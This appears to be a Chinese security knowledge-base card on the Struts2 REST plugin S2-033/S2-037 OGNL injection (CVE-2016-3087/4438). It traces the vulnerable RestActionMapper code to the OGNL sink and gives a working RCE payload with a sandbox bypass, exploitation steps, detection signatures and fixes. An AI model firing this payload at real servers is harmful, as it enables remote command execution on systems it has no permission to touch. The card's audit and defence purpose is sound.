---
id: web-java-framework-struts2-s2-033-s2-037-rest-dmi-ognl-rce
title: Struts2 REST 插件 S2-033/S2-037 动态方法调用 OGNL 注入：RestActionMapper 把 URL 路径方法段写入 ActionMapping.method，随后 getValue(methodName+"()") 求值 RCE
type: scenario
domain: web
path: web/java/framework/struts2
technique: struts2-rest-plugin-dynamic-method-invocation-ognl
tags:
- java
- struts2
- ognl
- expression-injection
- rce
- rest-plugin
- dynamic-method-invocation
- code-audit
cve:
- CVE-2016-3087
- CVE-2016-4438
severity: critical
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1297
  verified_at: '2026-12-15T08:01:31+08:00'
  notes: '已对照原文核对：RestActionMapper getMapping/handleDynamicMethodInvocation 的 ! 分支（allowDynamicMethodCalls，S2-033）与 parseNameAndNamespace / 分支（无 DMI 检查，S2-037）、ognlUtil.getValue(methodName+"()") sink、原文 PoC 与 #parameters 说明、11 张图均一致；原文未写 CVE，卡内 CVE-2016-3087/CVE-2016-4438 为公认公告映射；未实测'
url: /docs/web/java/framework/struts2/web-java-framework-struts2-s2-033-s2-037-rest-dmi-ognl-rce/
draft: false
kb_aliases:
- S2-033
- S2-037
- Struts2 REST 插件 RCE
- RestActionMapper
- handleDynamicMethodInvocation
- allowDynamicMethodCalls
- REST 动态方法调用 OGNL
- struts2-rest-plugin
---

## 一句话结论

Struts2 REST 插件 `RestActionMapper.getMapping()` 从 URL 解析 Action 名后会调用 `handleDynamicMethodInvocation()`，把 `!` 之后（或路径最后一段 `/` 之后）的字符串写入 `ActionMapping.method`；随后 `DefaultActionInvocation.invokeAction()` 把 `methodName + "()"` 交给 `OgnlUtil.getValue()` 求值，于是 URL 中的方法段就是 OGNL 表达式。`!method` 路径需 `struts.enable.DynamicMethodInvocation=true`（S2-033）；而 `parseNameAndNamespace()` 里按 `/` 取最后一段写 method 的路径没有任何 `allowDynamicMethodCalls` 检查（S2-037），关闭 DMI 也能打。

## 原理

- **入口**：`lib/struts2-rest-plugin-*.jar!/org/apache/struts2/rest/RestActionMapper.class` 的 `getMapping(HttpServletRequest, ConfigurationManager)`（图 03）：
  `uri = RequestUtils.getUri(request); uri = dropExtension(uri, mapping); ... parseNameAndNamespace(uri, mapping, configManager); handleSpecialParameters(request, mapping); ... handleDynamicMethodInvocation(mapping, mapping.getName());`
- **S2-033 分支**：`handleDynamicMethodInvocation`（图 04）取 `name.lastIndexOf("!")`，若存在 `!` 则 `mapping.setName(name.substring(0, exclamation))`，并且**仅当 `this.allowDynamicMethodCalls` 为 true** 时 `mapping.setMethod(name.substring(exclamation + 1))`，否则 `setMethod(null)`。所以开启动态方法调用时 `!<OGNL>` 成为 method。
- **S2-037 分支**：`parseNameAndNamespace()` 的后续逻辑（图 06）对 `fullName` 求 `lastIndexOf('/')` 与 `prevSlashPos`，在 `lastSlashPos > -1 && prevSlashPos > -1` 时直接 `mapping.setMethod(fullName.substring(lastSlashPos + 1))`，**没有 allowDynamicMethodCalls 判断**——URL 路径最后一段被无条件设为 method，因此关闭 DMI 也能打（S2-037）。
- **Sink**：`DefaultActionInvocation.invokeAction()`（图 02/05）执行 `methodResult = this.ognlUtil.getValue(methodName + "()", this.getStack().getContext(), action);`：方法名被拼上 `"()"` 后整段交给 OGNL 解析执行，URL 中注入的表达式因此成为 OGNL。
- **为什么用 `.json` 结尾 / `#parameters`**：REST 插件靠扩展名（如 `.json`）识别 format，payload 作为 method 段写在 `.json` 前，`dropExtension` 处理后方法名仍含表达式。payload 中的字符串参数（`obj` 的响应类名、`command` 的命令）通过请求参数 `#parameters.command[0]`、`#parameters.obj[0]` 传入——原文指出引号在传递中被转义会导致 OGNL 语法错误（图 10），改从 `#parameters`（Request parameters 映射，OGNL 上下文预置的 Parameters 作用域）取即可避免引号。
- **沙箱适配**：2.3.20+ 有 `struts.excludedClasses` 静态方法黑名单（见关联卡），此 PoC 首段用 `#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS` 覆盖 `_memberAccess` 把 SecurityMemberAccess 换成其父类 DefaultMemberAccess 实例，恢复对 `Runtime` 等 public 静态方法的访问。
- **回显**：`#rs=@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec(#parameters.command[0]).getInputStream())` 读命令输出；`#wr=#context[#parameters.obj[0]].getWriter()` 按 `obj=com.opensymphony.xwork2.dispatcher.HttpServletResponse` 取响应 writer，`print(#rs)` 后 `close()`。末尾 `#xx.toString` 作为表达式返回值交给方法调用（`...()` 追加在表达式末尾）。

## 触发条件

- 目标为 Struts2 REST 插件（`struts2-rest-plugin`）可用版本：`!` 分支要求 `struts.enable.DynamicMethodInvocation=true`（S2-033）；`/` 路径分支不依赖 DMI 开关（S2-037）。
- 请求能到达 REST 插件的 `RestActionMapper` 路由（REST 风格 URI，带 `.json` 等扩展名）。
- 目标是旧版本 Struts2（含易受影响的 xwork/rest-plugin），OGNL 沙箱未阻断静态方法（或配合 `_memberAccess` 覆盖绕过）。
- 攻击者可控制 URL 路径与查询参数；网关/WAF 未拦截路径中的 OGNL 特征字符。

## 利用步骤

1. 确认目标为 Struts2 REST 风格路由（如 `/orders/3`、`/orders/3.json`）与 `struts2-rest-plugin` 行为。
2. 构造 OGNL 载荷（以下为原文 PoC 的单行形态，命令通过 `command` 参数传入）：
   `#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS,#xx=123,#rs=@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec(#parameters.command[0]).getInputStream()),#wr=#context[#parameters.obj[0]].getWriter(),#wr.print(#rs),#wr.close(),#xx.toString`
3. **S2-033（DMI 开）**：把载荷放在 `!` 之后、`.json` 之前作为 method；**S2-037（DMI 关）**：把载荷放在路径最后一段（前面保留至少两段斜杠，如 `/orders/3/<payload>.json`）。
4. 查询串带上 `obj=com.opensymphony.xwork2.dispatcher.HttpServletResponse` 与 `command=<要执行的命令>`；`#parameters.obj[0]`/`#parameters.command[0]` 会取到它们。
5. 响应 body 中应出现命令输出（`#wr.print(#rs)` 写入 HttpServletResponse 的 writer）；无回显时可换 DNS/延时/写文件载荷验证。
6. 若被沙箱拦截，确认 payload 首段 `_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS` 是否生效（2.3.30+/2.5.2+ 需改走 OgnlUtil 清黑名单，见关联卡）。

## PoC

```text
# 原文 PoC（S2-033/037 共用的 OGNL 载荷；命令在末尾 command 参数）
#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS,#xx=123,#rs=@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec(#parameters.command[0]).getInputStream()),#wr=#context[#parameters.obj[0]].getWriter(),#wr.print(#rs),#wr.close(),#xx.toString.json?&obj=com.opensymphony.xwork2.dispatcher.HttpServletResponse&content=2908&command=open /Applications/Calculator.app
```

```text
# 形态示意（原文明示载荷；实际 URL 需 URL 编码）
# S2-033（需要 allowDynamicMethodCalls=true）：/orders/3/!<OGNL>.json?obj=...&command=...
# S2-037（无需 DMI）：/orders/3/<OGNL>.json?obj=com.opensymphony.xwork2.dispatcher.HttpServletResponse&command=<cmd>
```

关键源码（原文代码截图要点）：

```java
// RestActionMapper.handleDynamicMethodInvocation (S2-033)
int exclamation = name.lastIndexOf("!");
if (exclamation != -1) {
    mapping.setName(name.substring(0, exclamation));
    if (this.allowDynamicMethodCalls) {
        mapping.setMethod(name.substring(exclamation + 1));
    } else {
        mapping.setMethod((String) null);
    }
}
// RestActionMapper.parseNameAndNamespace 中按 / 取最后一段（S2-037，无 DMI 检查）
int lastSlashPos = fullName.lastIndexOf('/');
if (lastSlashPos > -1) {
    int prevSlashPos = fullName.lastIndexOf('/', lastSlashPos - 1);
    if (prevSlashPos > -1) {
        mapping.setMethod(fullName.substring(lastSlashPos + 1));
        fullName = fullName.substring(0, lastSlashPos);
        lastSlashPos = prevSlashPos;
    }
}
// DefaultActionInvocation.invokeAction → OGNL sink
methodResult = this.ognlUtil.getValue(methodName + "()", this.getStack().getContext(), action);
```

## 变体与关联

- 平台级抽象对照：[[web-java-framework-struts2-actionproxy-ognl-injection]]（ActionProxy getMethod/getNamespace/getActionName → OGNL 的泛化卡，无 PoC，未展开 REST 插件细节；本卡补全 RestActionMapper 的 S2-033/S2-037 两条分支与最小 PoC）。
- 沙箱绕过：[[web-java-framework-struts2-ognl-sandbox-excluded-classes-bypass]]（`_memberAccess` 覆盖为 DEFAULT_MEMBER_ACCESS / OgnlUtil 清黑名单）；[[web-java-framework-struts2-s2-005-memberaccess-allowstatic-bypass]]（更早期 allowStaticMethodAccess 开关绕过）。
- 同源 OGNL 注入：[[web-java-framework-struts2-s2-045-content-type-ognl-rce]]（Content-Type 入口）、[[web-java-framework-struts2-s2-057-namespace-alwaysselectfullnamespace-ognl-rce]]。
- CVE 公开映射：S2-033 = CVE-2016-3087，S2-037 = CVE-2016-4438（原文未写 CVE，按公告映射）。
- 变体：`!method` 改由其它 mapper（DefaultActionMapper）的 DMI 进入；把 `#parameters.command[0]` 换成 DNS/延时盲注；把 `obj` 换成 `com.opensymphony.xwork2.dispatcher.HttpServletResponse` 以外的输出通道。

## 检测与防御

- 检测：URL 路径/方法段出现 `%{`、`#_memberAccess`、`@ognl.`、`@java.lang.Runtime@`、`(#`、`#parameters` 等 OGNL 特征；含 `!` 后接长表达式或双斜杠后接表达式、以 `.json` 结尾的请求。
- 检测：响应中异常返回命令输出；请求带 `command`、`obj` 等可疑查询参数。
- 防御：升级 Struts2 至修复 S2-033/S2-037 的版本；关闭 `struts.enable.DynamicMethodInvocation`（但注意 S2-037 不依赖 DMI）；对 REST 路径段做严格标识符白名单（如 `[A-Za-z0-9_-]+`），拒绝 `@`、`#`、`(`、`)`、`,`、空格、引号；WAF 拦截路径中的 OGNL 特征；限制响应回显或做统一错误页。
